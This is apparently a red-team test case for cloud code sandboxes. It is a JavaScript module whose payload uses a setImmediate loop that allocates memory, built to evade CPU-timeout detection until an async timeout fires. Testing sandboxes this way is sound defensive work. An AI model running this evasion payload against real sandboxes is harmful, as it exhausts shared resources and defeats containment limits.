// === METADATA ===
// @id RT-028
// @name Async Infinite Loop Evasion
// @category sandbox-evasion
// @targets cloud
// @difficulty medium
// @technique Async infinite loop that evades CPU timeout but hits async timeout
// === END METADATA ===

// A synchronous infinite loop trips CPU-based detectors immediately. An async
// loop with setImmediate yields control back to the event loop, which some
// sandbox CPU-timeout implementations fail to track across ticks. The loop
// keeps allocating until an async resource timeout fires (often much later).

function payload() {
  return new Promise((resolve) => {
    const chunks = [];
    function tick() {
      chunks.push(Buffer.alloc(1024 * 1024, 'A').toString('base64'));
      setImmediate(tick);
    }
    setImmediate(tick);
    setTimeout(() => resolve({ loops: chunks.length }), 5000);
  });
}

module.exports = { id: 'RT-028', payload: payload };
